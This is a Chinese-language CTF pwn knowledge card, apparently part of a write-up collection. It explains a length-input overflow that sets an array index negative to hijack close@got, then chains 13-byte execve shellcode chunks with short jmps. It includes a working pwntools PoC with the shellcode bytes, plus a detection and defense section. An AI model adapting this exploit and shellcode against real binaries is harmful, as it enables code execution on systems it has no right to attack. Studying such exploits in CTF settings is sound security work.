---
id: ctf-pwn-length-overflow-index-negative-got-close-jmp-shellcode
title: length 输入溢出把索引数组下标改成负数 → 负偏移写 close@got，堆上 shellcode 拆 13 字节分块并用短 jmp 串联
type: scenario
domain: ctf
path: ctf/pwn
technique: length-overflow-index-negative-got-close-jmp-shellcode
tags:
- ctf
- pwn
- got-hijack
- negative-index
- overflow
- shellcode
- jmp-chain
- nx-off
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T18:58:50+08:00'
  notes: 已对照原文与 exp 核对：length 输入 "13"+8*NUL+p32(0xfffffff3) 溢出把索引数组下标改成 -13，hijack close@got，NX 关、堆可执行，4 段内容块 H1\xd2\x90\x90P\xeb\x18（xor rdx,rdx;nop;nop;push rax;jmp +0x18）、H\x8d=9\x00\x00\x00\xeb\x17（lea rdi,[rip+0x39];jmp +0x17）、^\xb0;\x0f\x05（pop rsi;mov al,0x3b;syscall）、"/bin/sh" 逐字节解码正确，最后发 "2" 触发，均与原文一致。dedup 复跑仅命中自身（trigram 1.0），同题材 E9 rel32/free@got 分块链为不同卡。无比赛名/来源 URL/文章 ID 泄漏。
url: /docs/ctf/pwn/ctf-pwn-length-overflow-index-negative-got-close-jmp-shellcode/
draft: false
kb_aliases:
- 负下标 GOT 劫持
- 溢出下标数组为负
- close@got 劫持
- 分块 shellcode 短 jmp 串联
- 13 字节 shellcode 块
---

## 一句话结论

note 类程序在 `add` 读入 length 时存在溢出，可把索引数组某条目覆盖成负数（如 `0xfffffff3` = −13）：负下标未经校验，写入地址 = 数组基址 + 负下标×步长 会回退到 GOT 附近，于是能把内容写进 `close@got`；NX 关闭（堆可执行）时，把 execve 壳代码拆成 4 段 ≤13 字节的内容块——`xor rdx,rdx` / `lea rdi,[rip+..]` / `pop rsi; mov al,0x3b; syscall` / `"/bin/sh"`——每段尾部用短跳 `jmp rel8`（`EB`）跳到下一块，触发 `close` 即沿链执行拿到 shell。

## 原理

- **溢出把下标变成负数**：`add` 处理 length 时把输入读进固定缓冲未限长；发送 `"13" + "\x00"*8 + p32(0xfffffff3)` 会溢出覆盖相邻的长度/下标数组项，使后续内容写入所用下标变成 `0xfffffff3`（有符号即 −13）。
- **负下标 OOB 写 GOT**：写内容的地址按 `base + index * stride` 计算且不校验 index ≥ 0；−13 让地址回退到数组之前，落在 GOT 区。原文选 `close@got`（Partial RELRO 可写），把第一段 shellcode 落进该槽，程序关闭/退出时调用 `close` 即跳到它。
- **分块 shellcode + 短跳串联**：每次写入内容仅 ~13 字节，整段 shellcode 装不下，于是按“指令片段 + 跳转”拆分（NX 关、堆可执行）：
  - chunk1 `H1\xd2\x90\x90P\xeb\x18` → `xor rdx,rdx; nop; nop; push rax; jmp +0x18`；
  - chunk2 `H\x8d=9\x00\x00\x00\xeb\x17` → `lea rdi,[rip+0x39]`（指向后面的 `"/bin/sh"`）`; jmp +0x17`；
  - chunk3 `^\xb0;\x0f\x05` → `pop rsi`（拿 rax 的 0 作 rsi=0）`; mov al,0x3b; syscall`（execve）；
  - chunk4 `"/bin/sh"` 字符串数据。
- **为什么成立**：负下标未校验使 GOT 变成可写目标；`EB rel8` 短跳只依赖各块之间的相对距离（相邻分配、差 ≤127 字节，按实际布局算 rel8），无需堆绝对地址；`lea rip-relative` 同样只依赖相对偏移。
- **边界**：需要 GOT 可写（Partial RELRO/无 BIND_NOW）、堆可执行（NX off）或改走 mprotect 变体；若块距 >127 字节需改 `E9 rel32`。

## 触发条件

- 菜单式 note 程序 `add` 的 length/索引输入可溢出覆盖下标数组，且对负下标不校验（`base + idx*stride` 直接算地址）。
- GOT 可写（Partial RELRO）、NX 关闭（堆可执行）。
- 利用后程序流程会调用被劫持的 GOT 函数（原文 `close`）。
- 各内容块在堆上位置相邻（或能算出相对距离），便于 `jmp rel8` 串联。

## 利用步骤

1. 逆向 `add`：length 读入固定缓冲无长度检查，可溢出覆盖下标数组项（负数）。
2. 计算目标负下标：`(target_got - base) / stride`；原文直接发 `p32(0xfffffff3)` = −13 命中 GOT 区。
3. 发送 `add(0, "13" + "\x00"*8 + p32(0xfffffff3), chunk1)`：溢出把下标置负，chunk1 写入 `close@got` 附近/对应槽。
4. 继续 `add` 写入 chunk2、chunk3 与 `"/bin/sh"`（按相邻分配确定 `eb 18`/`eb 17` 的跳转距离）。
5. 发送菜单退出（触发 `close`）：跳到 chunk1 → 短跳串到 `lea` 取 `"/bin/sh"` → `execve("/bin/sh", 0, 0)`。

## PoC

```python
from pwn import *

def add(index, length, content):
    p.sendline("1"); sleep(0.5)
    p.sendline(str(index)); sleep(0.5)
    p.sendline(length); sleep(0.5)
    p.sendline(content); sleep(0.5)

p = process("./note")
# length 溢出：把索引数组下标覆盖为 0xfffffff3 (-13)，内容为 chunk1
add(0, "13" + "\x00"*8 + p32(0xfffffff3), 'H1\xd2\x90\x90P\xeb\x18')  # xor rdx,rdx; nop;nop; push rax; jmp +0x18
add(0, "13", 'H\x8d=9\x00\x00\x00\xeb\x17')                            # lea rdi,[rip+0x39]; jmp +0x17
add(0, "13", '^\xb0;\x0f\x05')                                          # pop rsi; mov al,0x3b; syscall
add(0, "13", "/bin/sh")                                                 # rdi 指向该字符串
p.sendline("2")                                                         # 触发 close → 链执行
p.interactive()
```

## 变体与关联

- 同题材“分块 shellcode + 跳转串联 + GOT 劫持”见 [[ctf-pwn-shellcode-chain-fragment-jmp-rel32-free-got]]（8 字节片段、`E9 rel32` 链、free@got，参数为 /bin/sh 块指针）；本卡是 13 字节块、`EB rel8` 短跳、close@got，并用 `lea rip-relative` 自己取字符串、`pop rsi` 清 rsi，触发机制（length 溢出把下标写成负数）与 PoC 不同。
- 其它负下标 OOB 卡：[[ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget]]、菜单下标可为负覆盖返回地址的卡、堆菜单 getchar-'a' 无下界负下标调用函数指针的卡——本卡是“溢出改写下标数组”产生负下标。
- 若 NX 开：改为 mprotect/ROP 链，或把 shellcode 写进可执行段；块距超 127 改用 `E9 rel32`。

## 检测与防御

- 工程侧：add 的 length/索引读入用 `fgets`/限宽 `%n` 并做范围校验，绝不信任用户索引；负下标显式拒绝。
- 编译/链接：`-Wl,-z,relro,-z,now`（Full RELRO）让 GOT 只读，关闭本路径；开启 NX/堆不可执行。
- 检测：单个菜单接口高频提交超长数字串（含 `0xfffffff3` 之类）、内容里出现 `EB`/`E9` 短跳字节与 `/bin/sh`；二次检查下标是否为负。
- 分析：gdb 确认溢出后下标数组值；`checksec` 看 RELRO/NX；计算负下标 `(got - base)/stride`。
